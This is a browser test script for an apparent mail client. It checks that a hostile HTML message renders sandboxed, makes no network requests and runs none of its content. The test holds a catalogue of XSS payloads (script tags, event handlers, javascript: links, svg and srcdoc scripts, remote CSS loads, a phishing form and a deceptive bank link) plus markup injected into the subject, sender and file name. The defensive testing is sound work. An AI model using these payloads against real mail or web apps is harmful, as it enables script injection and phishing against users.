// SPDX-License-Identifier: MIT
// Copyright (c) 2026 The Bento authors
// bento/mail shows a hostile message without running it, fetching for it, or
// letting it into the app's own document.
//
//   npm run build:single --prefix mail && node scripts/test-mail-reader-browser.mjs
//
// A mail client renders what strangers send. This loads the BUILT shell, puts a
// document in it whose one HTML message tries everything (script, event
// handlers, javascript: links, a form, svg, @import, url() backgrounds, a meta
// refresh, a base, frames, objects, remote images, a tracking pixel, a link
// whose text names another site) and whose subject, sender name, attachment
// name and label are markup, then opens it and checks, in the packaged file:
//
//   1. opening the message makes NO network request;
//   2. the message frame has an EMPTY sandbox (no script, no popups, an opaque
//      origin the app itself cannot reach into) and a Content-Security-Policy
//      with default-src 'none';
//   3. none of the active content survives into the frame's DOM, and no
//      payload ran: the global they all set is undefined in every window;
//   4. the notice counts the blocked images; "Load for this message" requests
//      exactly those, and never the tracking pixel;
//   5. no link in the frame has an href, and clicking one there (plain, with a
//      modifier, middle button) goes nowhere; the reader lists the links, and
//      a deceptive one opens the destination dialog with its warning;
//   6. message-derived strings are TEXT in the app document: no element made
//      from a subject, a name, a file name or a label;
//   7. a 5,000-message document goes from loadDoc to a drawn list within a
//      bound (measured 45 ms on the build machine; the bound is about 3x).
//
// Every http(s) request is aborted and recorded: the rig never touches the
// network, and any attempt is a failure unless a step expects it.
//
// Mutation (run, judged by exit code): in mail-reader.ts pass `remote: true`
// to sanitizeHtml unconditionally -> 3 (remote src in the frame) and 4 (no
// notice) go red. 1 stays green, which is the second layer holding: the
// frame's policy still refuses the loads.
import { buildMessage, summarize } from '../mail/src/mime.ts'

const { chromium, webkit } = await import(process.env.PLAYWRIGHT_MODULE || 'playwright')
const ENGINE = process.env.BENTO_BROWSER === 'webkit' ? webkit : chromium

let checks = 0, failures = 0
const ok = (c, m) => { checks++; if (!c) { failures++; console.log(`  FAIL  ${m}`) } else console.log(`  ok    ${m}`) }
const SHELL = process.env.MAIL_SHELL || new URL('../mail/dist-single/Bento_Mail.bento.html', import.meta.url).href
const LIST_BOUND_MS = 150

const PWN = (n) => `window.PWNED=${n};try{parent.PWNED=${n}}catch(e){};try{top.PWNED=${n}}catch(e){}`
const HOSTILE_HTML = `<html><head>
<base href="https://evil.example/base/">
<meta http-equiv="refresh" content="0;url=https://evil.example/refresh">
<link rel="stylesheet" href="https://evil.example/link.css">
<style>@import url("https://evil.example/import.css"); body{background:url(https://evil.example/bg.png)} .keep{color:#a00}</style>
</head><body onload="${PWN(1)}" background="https://evil.example/body.png">
<script>${PWN(2)}</script>
<p class="keep">Visible text of the message.</p>
<img src="https://img.example/one.png" width="300" height="80" alt="one" onerror="${PWN(3)}" onload="${PWN(3)}">
<img src="https://img.example/two.png" alt="two">
<img src="https://track.example/pixel.gif" width="1" height="1" alt="">
<img src="x" onerror="${PWN(4)}">
<a href="javascript:${PWN(5)}">a javascript link</a>
<a href="https://evil.example/login" onclick="${PWN(6)}">www.mybank.example/login</a>
<form action="https://evil.example/form" method="post"><input name="user"><button type="submit">Sign in</button></form>
<svg onload="${PWN(7)}"><script>${PWN(8)}</script><a href="javascript:${PWN(8)}"><text>svg</text></a></svg>
<iframe src="https://evil.example/frame"></iframe>
<iframe srcdoc="&lt;script&gt;${PWN(9)}&lt;/script&gt;"></iframe>
<object data="https://evil.example/object"></object><embed src="https://evil.example/embed">
<div style="background:url(https://evil.example/div.png);width:40px" onmouseover="${PWN(10)}">a styled div</div>
<math><mtext><script>${PWN(11)}</script></mtext></math>
</body></html>`

const SUBJECT = '<img src=x onerror=window.PWNED=20>'
const SENDER = '<script>window.PWNED=21</script>'
const LABEL = '<b onmouseover=window.PWNED=22>label</b>'
const FILENAME = '<img src=x onerror=window.PWNED=23>.txt'
const b64 = (s) => Buffer.from(s, 'utf8').toString('base64')
const hostileRaw = [
  `From: "${SENDER.replace(/"/g, '')}" <mallory@evil.example>`,
  'To: you@example.com',
  'Reply-To: other@evil.example',
  `Subject: ${SUBJECT}`,
  'Date: Mon, 30 Nov 2026 10:00:00 +0000',
  'Message-ID: <hostile@evil.example>',
  'MIME-Version: 1.0',
  'Content-Type: multipart/mixed; boundary="mix"',
  '',
  '--mix',
  'Content-Type: text/html; charset=utf-8',
  'Content-Transfer-Encoding: base64',
  '',
  b64(HOSTILE_HTML).replace(/(.{76})/g, '$1\r\n'),
  '--mix',
  `Content-Type: text/plain; name="${FILENAME}"`,
  `Content-Disposition: attachment; filename="${FILENAME}"`,
  '',
  'attached',
  '--mix--',
  '',
].join('\r\n')

const stored = (id, raw, flags = {}, labels = []) => ({ id, raw, sum: summarize(raw), flags, labels, added: 1 })

const browser = await ENGINE.launch({ executablePath: process.env.CHROME_PATH, headless: true })
try {
  const context = await browser.newContext({ viewport: { width: 1440, height: 900 } })
  const p = await context.newPage()
  const errors = []
  const requests = []
  const popups = []
  p.on('pageerror', (e) => errors.push(e.message))
  context.on('page', (pg) => { if (pg !== p) popups.push(pg.url()) })
  await context.route(/^https?:/, (r) => { requests.push(r.request().url()); return r.abort() })
  await p.goto(SHELL)
  await p.waitForFunction(() => window.bento?.doc)
  const shellUrl = p.url()

  // ── the hostile document
  await p.evaluate(({ hostile, label }) => {
    const d = JSON.parse(window.bento.serialize())
    // a fresh file opens with sample mail and events: start from an empty mailbox
    for (const f of d.folders) f.messages = []
    for (const c of d.calendars) c.events = []
    d.labels = []
    d.labels.push({ id: 'l-x', name: label, color: '#E5484D' })
    d.folders.find((f) => f.role === 'inbox').messages.push(hostile)
    window.bento.loadDoc(JSON.stringify(d))
  }, { hostile: stored('m-hostile', hostileRaw, {}, ['l-x']), label: LABEL })
  await p.waitForSelector('.mv-row')
  ok(await p.locator('.mv-row').count() === 1, 'the document loads and the list shows its one conversation')
  await p.click('.mv-row')
  await p.waitForSelector('iframe.m-frame')
  const mf = async () => (await p.$('iframe.m-frame')).contentFrame()
  await p.frameLocator('iframe.m-frame').locator('text=Visible text of the message.').waitFor()
  await p.waitForTimeout(400)

  ok(requests.length === 0, `opening the message makes no network request (${JSON.stringify(requests)})`)

  const outside = await p.evaluate(() => {
    const f = document.querySelector('iframe.m-frame')
    return { sandbox: f.getAttribute('sandbox'), reachable: f.contentDocument !== null, height: f.getBoundingClientRect().height }
  })
  const frame = await (await mf()).evaluate(() => {
    const d = document
    const all = Array.from(d.querySelectorAll('*'))
    const css = Array.from(d.querySelectorAll('style')).map((s) => s.textContent).join('\n') + all.map((e) => e.getAttribute('style') ?? '').join('\n')
    return {
      csp: d.querySelector('meta[http-equiv="Content-Security-Policy"]')?.getAttribute('content') ?? '',
      count: Object.fromEntries(['script', 'form', 'input', 'button', 'svg', 'math', 'iframe', 'object', 'embed', 'link', 'meta[http-equiv="refresh" i]', 'base[href]']
        .map((s) => [s, d.querySelectorAll(s).length])),
      handlers: all.flatMap((e) => Array.from(e.attributes).filter((a) => /^on/i.test(a.name)).map((a) => `${e.localName}@${a.name}`)),
      jsLinks: Array.from(d.querySelectorAll('[href], [src], [action], [background]')).map((e) => e.getAttribute('href') ?? e.getAttribute('src') ?? e.getAttribute('action') ?? e.getAttribute('background')).filter((v) => /^\s*javascript:/i.test(v) || /^https?:/i.test(v) && !/^https:\/\/evil\.example\/login$/.test(v)),
      hasImport: /@import/i.test(css), hasUrl: /url\s*\(/i.test(css), keptRule: /\.keep\s*\{/.test(css),
      text: d.body.textContent,
      framePwned: typeof window.PWNED,
      hrefs: d.querySelectorAll('[href]').length,
      origin: String(window.origin),
    }
  })
  ok(outside.sandbox === '' && frame.origin === 'null' && !outside.reachable,
    `the frame's sandbox is empty, its origin is opaque, and the app cannot reach into it ("${outside.sandbox}", ${frame.origin}, ${outside.reachable})`)
  ok(outside.height >= 240, `the frame has a readable fixed height (${outside.height}px)`)
  ok(frame.hrefs === 0, `nothing in the frame has an href (${frame.hrefs})`)
  ok(/default-src 'none'/.test(frame.csp) && !/script-src|unsafe-eval/.test(frame.csp) && !/https?:/.test(frame.csp),
    `the frame runs under a CSP with default-src 'none' and no network source (${frame.csp})`)
  for (const [sel, n] of Object.entries(frame.count)) ok(n === 0, `no <${sel}> in the frame (${n})`)
  ok(frame.handlers.length === 0, `no on* attribute in the frame (${frame.handlers})`)
  ok(frame.jsLinks.length === 0, `no javascript: link and no remote src, action or background in the frame (${JSON.stringify(frame.jsLinks)})`)
  ok(!frame.hasImport && !frame.hasUrl, 'no @import and no url() in any style in the frame')
  ok(frame.keptRule && frame.text.includes('Visible text of the message.'), 'the harmless rule and the message text are still there')
  const pwned = await p.evaluate(() => [typeof window.PWNED, typeof window.top.PWNED])
  ok(pwned.every((t) => t === 'undefined') && frame.framePwned === 'undefined', `no payload ran: PWNED is undefined in the app and in the frame (${pwned}, ${frame.framePwned})`)

  // ── notices
  const notices = await p.evaluate(() => Object.fromEntries(Array.from(document.querySelectorAll('.mv-notice')).map((n) => [n.dataset.kind, n.querySelector('.mv-notice-text').textContent])))
  ok(notices.remote === '2 remote images were not loaded', `the notice counts the blocked images (${notices.remote})`)
  ok(notices.trackers === '1 tracking image was removed', `the tracking pixel is reported as removed (${notices.trackers})`)
  ok(/^Replies go to a different address: other@evil\.example$/.test(notices.replyto ?? ''), `a different Reply-To is shown (${notices.replyto})`)
  ok(notices.first === 'First message from this address', 'a first-time sender is marked')
  const shown = await p.evaluate(() => document.querySelector('.mv-msg .mv-from').textContent)
  ok(shown.includes('<mallory@evil.example>'), `the sender's address is on screen beside the name (${shown})`)

  // ── the deceptive link
  const inFrame = p.frameLocator('iframe.m-frame').locator('a', { hasText: 'mybank' })
  for (const how of [{}, { modifiers: ['ControlOrMeta'] }, { modifiers: ['Shift'] }, { button: 'middle' }]) await inFrame.click(how)
  await p.waitForTimeout(300)
  ok(p.url() === shellUrl && popups.length === 0 && requests.length === 0 && (await mf()).url() === 'about:srcdoc' && await p.locator('.mv-linkdlg').count() === 0,
    `clicking the link in the frame, four ways, goes nowhere (${popups.length}, ${JSON.stringify(requests)}, ${(await mf()).url()})`)
  ok(await p.locator('.mv-link-item').count() === 1, 'the reader lists the one real link, and not the javascript: one')
  await p.click('.mv-link-item')
  await p.waitForSelector('.mv-linkdlg')
  const dlg = await p.evaluate(() => ({
    host: document.querySelector('.mv-link-host')?.textContent,
    url: document.querySelector('.mv-link-url')?.textContent,
    warns: Array.from(document.querySelectorAll('.mv-link-warn')).map((n) => n.textContent),
  }))
  ok(dlg.host === 'evil.example' && dlg.url === 'https://evil.example/login', `the dialog shows where the link really goes (${dlg.host}, ${dlg.url})`)
  ok(dlg.warns.some((w) => w.includes('names a different site')), `with the warning that the text names another site (${JSON.stringify(dlg.warns)})`)
  ok(p.url() === shellUrl && popups.length === 0 && requests.length === 0, `and nothing navigated, opened or was requested (${p.url() === shellUrl}, ${popups.length}, ${requests.length})`)
  await p.keyboard.press('Escape')
  ok(await p.locator('.mv-linkdlg').count() === 0, 'Esc closes the dialog')
  await p.frameLocator('iframe.m-frame').locator('a', { hasText: 'javascript' }).click()
  await p.waitForTimeout(150)
  ok(await p.locator('.mv-linkdlg').count() === 0 && p.url() === shellUrl && await p.evaluate(() => typeof window.PWNED) === 'undefined',
    'the javascript: link is dead text: no dialog, no navigation, nothing ran')

  // ── message-derived strings are text in the app document
  const app = await p.evaluate(() => {
    const all = Array.from(document.querySelectorAll('#app *, .mv-overlay *, .mv-menu *'))
    return {
      imgs: document.querySelectorAll('img').length,
      bolds: document.querySelectorAll('#app b').length,
      scripts: document.querySelectorAll('#app script').length,
      handlers: all.filter((e) => Array.from(e.attributes).some((a) => /^on/i.test(a.name))).length,
      rowSubject: document.querySelector('.mv-row-subject').textContent,
      readSubject: document.querySelector('.mv-subject').textContent,
      rowFrom: document.querySelector('.mv-row-from').textContent,
      label: document.querySelector('.mv-side-item[data-label] .mv-side-name').textContent,
      att: document.querySelector('.mv-att-name').textContent,
    }
  })
  ok(app.imgs === 0 && app.bolds === 0 && app.scripts === 0 && app.handlers === 0,
    `no element in the app document was made from message text (img ${app.imgs}, b ${app.bolds}, script ${app.scripts}, on* ${app.handlers})`)
  ok(app.rowSubject === SUBJECT && app.readSubject === SUBJECT, `a subject that is markup is shown as its characters (${app.rowSubject})`)
  ok(app.rowFrom === SENDER.replace(/"/g, ''), `so is a sender name (${app.rowFrom})`)
  ok(app.label === LABEL, `and a label name (${app.label})`)
  ok(app.att.includes('img src=x onerror'), `and an attachment's file name, made safe to save under (${app.att})`)
  ok(await p.evaluate(() => typeof window.PWNED) === 'undefined', 'and still nothing ran')

  // ── loading images, on request
  await p.click('.mv-notice[data-kind="remote"] button:has-text("Load for this message")')
  await p.frameLocator('iframe.m-frame').locator('img[src^="https://img.example/"]').first().waitFor({ state: 'attached' })
  await p.waitForTimeout(600)
  const asked = [...new Set(requests)].sort()
  ok(JSON.stringify(asked) === JSON.stringify(['https://img.example/one.png', 'https://img.example/two.png']),
    `"Load for this message" requests exactly the two pictures, and not the tracking pixel (${JSON.stringify(asked)})`)
  ok(await p.locator('.mv-notice[data-kind="remote"]').count() === 0 && await p.locator('.mv-notice[data-kind="trackers"]').count() === 1,
    'the blocked-images notice is gone; the tracker stays removed')
  ok(await p.evaluate(() => localStorage.getItem(`bento-mail-remote-${window.bento.doc.docId}`)) === null,
    'loading for one message adds no sender to the allow-list')
  // WebKit reports the rig's own contentDocument probe above as one page error.
  const probe = ENGINE === webkit ? errors.filter((e) => /^Blocked a frame .*lacks the "allow-same-origin" flag/.test(e)) : []
  ok(probe.length <= 1 && errors.length === probe.length, `no page error (${JSON.stringify(errors)})`)

  // ── a large mailbox draws within the bound
  const big = []
  for (let i = 0; i < 5000; i++) {
    const reply = i % 3 !== 0
    big.push(stored(`m-${i}`, buildMessage({
      from: { name: `Sender ${i % 40}`, addr: `sender${i % 40}@example.org` }, to: [{ name: '', addr: 'you@example.com' }],
      subject: `Subject ${reply ? i - (i % 3) : i}`, text: `Message number ${i}.\nA second line of text for the snippet.\n`,
      date: Date.UTC(2026, 0, 1) + i * 600_000, messageId: `big-${i}@example.org`, inReplyTo: reply ? `big-${i - 1}@example.org` : undefined,
    }), { seen: i % 4 === 0 }))
  }
  const before = requests.length
  const timing = await p.evaluate(async (messages) => {
    const d = JSON.parse(window.bento.serialize())
    // a fresh file opens with sample mail and events: start from an empty mailbox
    for (const f of d.folders) f.messages = []
    for (const c of d.calendars) c.events = []
    d.labels = []
    d.folders.find((f) => f.role === 'inbox').messages = messages
    const json = JSON.stringify(d)
    const t0 = performance.now()
    window.bento.loadDoc(json)
    const rows = document.querySelectorAll('.mv-row').length
    const built = performance.now() - t0
    await new Promise((r) => requestAnimationFrame(() => requestAnimationFrame(r)))
    return { rows, built, painted: performance.now() - t0, count: document.querySelector('.mv-list-count').textContent, bytes: json.length }
  }, big)
  ok(timing.rows === 200 && timing.count === '1,667 conversations', `5,000 messages: the list draws a window of rows over all the conversations (${timing.rows} rows, ${timing.count})`)
  ok(timing.painted < LIST_BOUND_MS, `from loadDoc to a painted list in ${timing.painted.toFixed(0)} ms (rows built in ${timing.built.toFixed(0)} ms; bound ${LIST_BOUND_MS} ms; ${(timing.bytes / 1e6).toFixed(1)} MB document)`)
  await p.evaluate(() => { const b = document.querySelector('.mv-rows'); b.scrollTop = b.scrollHeight })
  await p.waitForFunction(() => document.querySelectorAll('.mv-row').length > 200)
  ok(await p.locator('.mv-row').count() === 400, 'scrolling to the end draws the next window of rows')
  ok(requests.length === before, 'and a large mailbox makes no request either')
  await p.close()
} finally {
  await browser.close()
}
console.log(`\n${checks - failures}/${checks} checks passed`)
if (failures) process.exit(1)
